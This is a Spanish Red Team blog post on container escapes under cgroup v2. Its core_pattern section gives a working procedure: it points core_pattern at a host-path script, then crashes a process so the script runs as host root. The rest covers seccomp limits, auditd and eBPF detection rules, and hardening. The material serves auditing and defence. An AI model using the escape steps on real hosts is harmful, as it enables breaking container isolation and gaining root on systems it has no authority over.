---
title: "Escapes en Contenedores Modernos: cgroup v2, core_pattern y Límites de Seccomp"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, Contenedores, cgroup, seccomp, eBPF, OpSec]
date: 2027-01-04
published: true
page_id: 41
---

{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}
{% assign _039_capabilities_namespaces = site.posts | where: "page_id", 39 | first %}
{% assign _040_escapes_contenedores_namespaces = site.posts | where: "page_id", 40 | first %}

En <a href="{{ _040_escapes_contenedores_namespaces.url }}" target="_blank" rel="noopener noreferrer">Escapes de Contenedores y Namespaces en Linux</a> cubrimos el arco clásico: `cap_sys_admin`, *ambient capabilities* y el abuso de `release_agent` en **cgroup v1**. Sin embargo, en hosts modernos que usan **cgroup v2**, ese vector clásico no existe.

Este artículo funciona como la continuación directa en entornos modernos: qué cambia estructuralmente al pasar a **cgroup v2**, cómo opera por dentro el vector de **`/proc/sys/kernel/core_pattern`**, cómo evaluar los límites reales de **`seccomp`** desde dentro del contenedor y cómo construir detección de alta fidelidad con **`auditd`** y **`eBPF`**.

> **Aviso de laboratorio:** Todas las pruebas y comandos de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | GNU/Linux moderno (`cgroup v2` unificado, Docker/Podman/containerd) |
| **Herramientas** | `stat`, `grep`, `sed`, `cat`, `auditd`, `eBPF` (`bpftrace` / Cilium Tetragon) |
| **Enfoque** | Jerarquía `cgroup v2`, abuso de `core_pattern`, evaluación de `seccomp` (`io_uring` / ABI 32-bit) y *hardening* verificable |
| **Relación** | Continuación directa de Capabilities/Namespaces (`#039`) y Escapes de Contenedores (`#040`) |

## Índice

* [1. Diagnóstico rápido: qué versión de cgroup y qué filtros tienes enfrente](#diagnostico-moderno)
* [2. Qué cambia con `cgroup v2` (y el fin de `release_agent`)](#cgroup-v2)
* [3. Abuso de `/proc/sys/kernel/core_pattern`: ejecución en el host sin `release_agent`](#core-pattern)
* [4. Límites reales de `seccomp`: leer el filtro y entender qué bloquea](#limites-seccomp)
* [5. Detección moderna (`auditd` / `eBPF`) y *hardening* práctico](#deteccion-hardening)
* [6. Matriz rápida de verificación en entornos modernos](#matriz-verificacion)

<br>

---

<div id="diagnostico-moderno"></div>

## 1. Diagnóstico rápido: qué versión de cgroup y qué filtros tienes enfrente

Antes de probar cualquier técnica de escape en un contenedor, conviene validar en dos segundos si el host corre **cgroup v1**, **modo híbrido** o **cgroup v2 (jerarquía unificada)**, junto con el estado de `Seccomp`, `NoNewPrivs` y el `uid_map` real:

```bash
# Comprobar si /sys/fs/cgroup es cgroup2fs (v2) o tmpfs (v1/híbrido)
❯ stat -fc %T /sys/fs/cgroup/

# Ver los montajes de cgroup visibles dentro del contenedor
❯ grep cgroup /proc/self/mountinfo | head -n 10

# Verificar capacidades, NoNewPrivs, filtro Seccomp y mapeo de UID
❯ grep -E '^(Cap|NoNewPrivs|Seccomp|Seccomp_filters)' /proc/self/status
❯ cat /proc/self/uid_map
```

* Si `stat` devuelve **`cgroup2fs`**, estás en **cgroup v2 unificado**.
* Si devuelve **`tmpfs`**, el host aún expone **cgroup v1** (o híbrido), donde `release_agent` podría seguir presente si el contenedor tiene los privilegios adecuados.
* Si `uid_map` muestra `0 0 4294967295`, el `root` del contenedor coincide con el `root` del host; si muestra un rango desplazado (como `0 100000 65536`), hay aislamiento real por *user namespace*.

<br>

---

<div id="cgroup-v2"></div>

## 2. Qué cambia con `cgroup v2` (y el fin de `release_agent`)

En **cgroup v1**, cada controlador (`memory`, `cpu`, `pids`, `rdma`, etc.) tenía su propia jerarquía independiente y existían archivos heredados como `notify_on_release` y **`release_agent`**. Cuando un contenedor mal configurado permitía escribir en ellos, el kernel invocaba un binario directamente en el *namespace* del host al vaciarse el cgroup mediante `call_usermodehelper()`.

**cgroup v2** rediseña ese modelo de raíz mediante tres principios estructurales:

1. **Eliminación de `release_agent`:** la jerarquía unificada de v2 ya no dispone de *helpers* ejecutados por el kernel cuando un cgroup queda vacío. El exploit clásico de `#040` simplemente **no existe** en v2.
2. **Jerarquía única y regla *no internal processes*:** un proceso solo puede residir en nodos hoja; los controladores se habilitan explícitamente de arriba abajo mediante `cgroup.controllers` y `cgroup.subtree_control`. Un contenedor con su propio `cgroup namespace` no puede escalar ni modificar controladores fuera de su subárbol delegado.
3. **Delegación segura con `user namespaces`:** incluso cuando un *runtime rootless* (como Podman o Docker rootless) delega un subárbol `cgroup v2` a un usuario normal para gestionar límites de CPU o memoria, el aislamiento se mantiene firme porque el kernel valida los permisos contra el *user namespace* del propietario (en línea con <a href="{{ _039_capabilities_namespaces.url }}" target="_blank" rel="noopener noreferrer">Abuso de Capabilities de Linux y Namespaces</a>).

### Inspección rápida de la jerarquía v2

```bash
# Ver el cgroup exacto del proceso actual dentro de la jerarquía unificada
❯ cat /proc/self/cgroup

# Comprobar qué controladores están disponibles y cuáles delegados al subárbol
❯ cat /sys/fs/cgroup/cgroup.controllers
❯ cat /sys/fs/cgroup/cgroup.subtree_control 2>/dev/null
```

### ¿Qué sí sigue importando en una auditoría con `cgroup v2`?

Aunque `release_agent` desapareció, un contenedor con **`--privileged`**, **`CAP_SYS_ADMIN` sin `user namespace`** o un montaje inseguro de `/sys/fs/cgroup` en lectura/escritura sigue teniendo una superficie peligrosa:

* **Denegación de servicio o sabotaje de límites:** alterar `memory.max`, `cpu.max` o `pids.max` del subárbol si no existe un `cgroup namespace` aislado.
* **Desplazamiento hacia otros vectores del host:** cuando `cgroup v2` cierra la puerta de `release_agent`, la auditoría se desplaza naturalmente hacia **montajes de dispositivos reales (`/dev`)**, **`docker.sock` / `containerd.sock`**, **`/proc/sys/kernel/core_pattern`** o perfiles **`seccomp`** ausentes.

<br>

---

<div id="core-pattern"></div>

## 3. Abuso de `/proc/sys/kernel/core_pattern`: ejecución en el host sin `release_agent`

Cuando un contenedor cuenta con escritura sobre **`/proc/sys/kernel/core_pattern`** (por ejemplo, un montaje de `procfs` sin restricciones o una configuración privilegiada), existe un mecanismo del propio kernel que puede ejecutar un manejador de *core dumps*. Es una exposición de alto impacto y no debe confundirse con una configuración normal de contenedores.

### Cómo funciona internamente

Normalmente, `core_pattern` define el nombre del archivo donde se vuelca la memoria de un proceso que falla (*crash*), usando especificadores como `%p` (PID), `%e` (nombre del ejecutable) o `%u` (UID). Sin embargo, si el contenido empieza con el carácter pipe **`|`**, el kernel puede invocar un manejador mediante `call_usermodehelper()` cuando ocurre un fallo. El programa resultante se ejecuta con privilegios elevados y en un contexto administrado por el kernel; la ruta usada debe existir en el espacio de archivos visible por ese manejador.

```text
[Proceso en contenedor] --(SIGSEGV)--> [Kernel Linux] --(lee |cmd en core_pattern)--> [Ejecuta cmd como root en el HOST]
```

### Condiciones necesarias (y por qué falla en contenedores endurecidos)

1. Permiso de **escritura** sobre `/proc/sys/kernel/core_pattern` (en contenedores estándar con Docker/containerd, `/proc/sys` se monta como **solo lectura** y el sysctl suele estar protegido por el namespace de usuario).
2. Conocer la **ruta real en el host** del *script* o binario que se quiere ejecutar (en contenedores basados en `overlay2`, puede encontrarse consultando `upperdir=` dentro de `/proc/self/mountinfo`).

### Verificación paso a paso en laboratorio

```bash
# 1. Comprobar el valor actual y si /proc/sys está montado como ro o rw
❯ cat /proc/sys/kernel/core_pattern
❯ grep ' /proc/sys ' /proc/self/mountinfo

# 2. En un contenedor privilegiado de laboratorio, localizar la ruta overlay del host
❯ sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -n 1
```

Si en el laboratorio `/proc/sys/kernel/core_pattern` es escribible (`rw`):

```bash
# 3. Crear el script de prueba dentro del contenedor y darle ejecución
❯ cat <<'EOF' > /tmp/poc_core.sh
#!/bin/sh
id > /tmp/core_escape_poc
EOF
❯ chmod +x /tmp/poc_core.sh

# 4. Escribir la ruta traducida del host en core_pattern (precedida por |)
❯ echo "|<UPPERDIR_DEL_HOST>/tmp/poc_core.sh" > /proc/sys/kernel/core_pattern

# 5. Provocar un SIGSEGV controlado en un proceso hijo para disparar el kernel helper
❯ sh -c 'kill -SEGV $$'
```

*(Nota: en un entorno real de auditoría, nunca dejes `core_pattern` modificado; restaura inmediatamente el valor original tras validar la exposición).*

<br>

---

<div id="limites-seccomp"></div>

## 4. Límites reales de `seccomp`: leer el filtro y entender qué bloquea

**Seccomp (Secure Computing Mode)** en modo filtro (`Seccomp: 2`) actúa como un firewall de llamadas al sistema (*syscalls*) aplicado mediante programas eBPF/cBPF. Docker, Podman y Kubernetes aplican por defecto perfiles (`RuntimeDefault`) que bloquean decenas de *syscalls* peligrosas (`mount`, `unshare`, `pivot_root`, `keyctl`, `ptrace`, `perf_event_open`, `kexec_load`, etc.) incluso si el proceso conserva ciertas *capabilities*.

### Qué te dice `/proc/self/status`

```bash
❯ grep -E '^(Seccomp|Seccomp_filters)' /proc/self/status
Seccomp:          2
Seccomp_filters:  1
```

* **`Seccomp: 0`:** sin filtro (habitual en contenedores `--privileged` o lanzados con `--security-opt seccomp=unconfined`).
* **`Seccomp: 2`:** filtro activo. El número en `Seccomp_filters` indica cuántos filtros BPF apilados debe superar cada *syscall*.

### Cómo comprobar si una *syscall* crítica está bloqueada o permitida

No necesitas intentar un exploit completo para saber si un filtro está funcionando: basta con probar una llamada inofensiva que devuelva **`EPERM`** (bloqueada por *seccomp* o falta de privilegios) frente a **`EINVAL`/`ENOENT`** (el kernel sí recibió la *syscall*, lo que significa que *seccomp* no la bloqueó):

* Si `unshare -r` devuelve `Operation not permitted` inmediatamente en un contenedor con *capabilities*, puede indicar que `seccomp`, `AppArmor` o la falta de una capacidad requerida están bloqueando la operación. La interpretación debe contrastarse con el perfil aplicado y con una prueba controlada de la misma llamada.

### Por qué `seccomp` no es una bala de plata

1. **No inspecciona la semántica de negocio:** `seccomp` decide sobre la *syscall* y sus argumentos numéricos/flags, pero no entiende si un `openat()` + `write()` está abusando de un *socket* Unix montado (`docker.sock`) o de un archivo de configuración compartido.
2. **Desactivación accidental en despliegues:** muchos *charts* de Kubernetes y *pipelines* de CI/CD añaden `seccomp=unconfined` o `privileged: true` para "arreglar" errores de permisos sin evaluar el impacto real.
3. **Diferencias entre arquitecturas y `io_uring`:** un perfil personalizado mal escrito que solo filtra la ABI de 64 bits (`x86_64`) sin contemplar *syscalls* de compatibilidad de 32 bits o interfaces asíncronas modernas como **`io_uring`** puede dejar huecos inesperados si el kernel no las restringe explícitamente.

<br>

---

<div id="deteccion-hardening"></div>

## 5. Detección moderna (`auditd` / `eBPF`) y *hardening* práctico

Tal como planteamos en <a href="{{ _031_evasion_deteccion_opsec.url }}" target="_blank" rel="noopener noreferrer">Evasión de Detección y OpSec en Linux</a>, intentar detectar escapes de contenedores vigilando nombres de comandos (`cat`, `sh`, `python3`) genera demasiado ruido. La telemetría de alto valor apunta directamente a las **rutas críticas del kernel y a las *syscalls* de transición**:

### Reglas `auditd` de alta fidelidad

```bash
# Vigilar cualquier intento de escritura sobre core_pattern
-w /proc/sys/kernel/core_pattern -p w -k container_core_pattern

# Vigilar escrituras en /proc/sys/kernel/ (otros sysctls críticos)
-w /proc/sys/kernel/ -p w -k kernel_sysctl_write

# Vigilar llamadas a mount y setns/unshare ejecutadas fuera de procesos base
-a always,exit -F arch=b64 -S mount,unshare,setns -k ns_manipulation
```

### Ejemplo práctico con `eBPF` (`bpftrace`)

En nodos con alta densidad de contenedores (Kubernetes), **`eBPF`** (mediante herramientas como Cilium Tetragon, Falco o sondas directas en `bpftrace`) permite correlacionar el *cgroup* y el *namespace* directamente en el kernel con impacto mínimo de CPU:

```bash
# Trazar en vivo cualquier apertura de core_pattern en el host con PID y comando
❯ sudo bpftrace -e 'tracepoint:syscalls:sys_enter_openat /str(args->filename) == "/proc/sys/kernel/core_pattern"/ { printf("PID %d (%s) accedió a core_pattern\n", pid, comm); }'
```

Este enfoque detecta intentos de abuso incluso si el atacante **no usa binarios estándar** (por ejemplo, si escribe en `core_pattern` desde Python, Go o un binario compilado a medida).

### Checklist de *hardening* verificable

1. **Confirmar `cgroup v2` en todos los nodos** y evitar montar `/sys/fs/cgroup` en modo lectura/escritura dentro de contenedores de aplicación.
2. **Mantener `/proc/sys` en solo lectura** (`ro`) y prohibir `--privileged` salvo casos de infraestructura estrictamente aislados.
3. **Aplicar `NoNewPrivs` (`--security-opt=no-new-privileges:true`)** junto con el perfil `seccomp` por defecto (`RuntimeDefault` en Kubernetes) y `AppArmor` / `SELinux`.
4. **Habilitar `user namespaces` (rootless containers)** siempre que la carga de trabajo lo permita, para que `uid=0` dentro del contenedor nunca coincida con `root` en el host.

<br>

---

<div id="matriz-verificacion"></div>

## 6. Matriz rápida de verificación en entornos modernos

| Comprobación | Comando / Archivo | Señal de riesgo |
| :--- | :--- | :--- |
| **Versión de cgroup** | `stat -fc %T /sys/fs/cgroup/` | `tmpfs` (v1) en lugar de `cgroup2fs` (v2). |
| **Mapeo de usuario** | `cat /proc/self/uid_map` | `0 0 4294967295` en contenedores de aplicación no confiables. |
| **Estado de `core_pattern`** | `grep ' /proc/sys ' /proc/self/mountinfo` | `/proc/sys` montado con permiso `rw` (escribible). |
| **Filtro `seccomp`** | `grep Seccomp /proc/self/status` | `Seccomp: 0` (`unconfined`) en despliegues estándar. |
| **Elevación de privilegios** | `grep NoNewPrivs /proc/self/status` | `NoNewPrivs: 0` combinado con binarios SUID o *file caps*. |
| **Detección clave** | `auditd` / `eBPF` sobre `core_pattern` y `mount` | Escrituras inesperadas a `sysctl` o *syscalls* de *namespace*. |

# Cierre

Con **cgroup v2**, `seccomp` por defecto y `NoNewPrivs`, el listón para escapar de un contenedor moderno sube considerablemente. Entender exactamente qué cambia respecto a **cgroup v1** —y cómo fallan controles aparentemente simples como un `/proc/sys` escribible— marca la diferencia entre ejecutar recetas antiguas y auditar con criterio real.
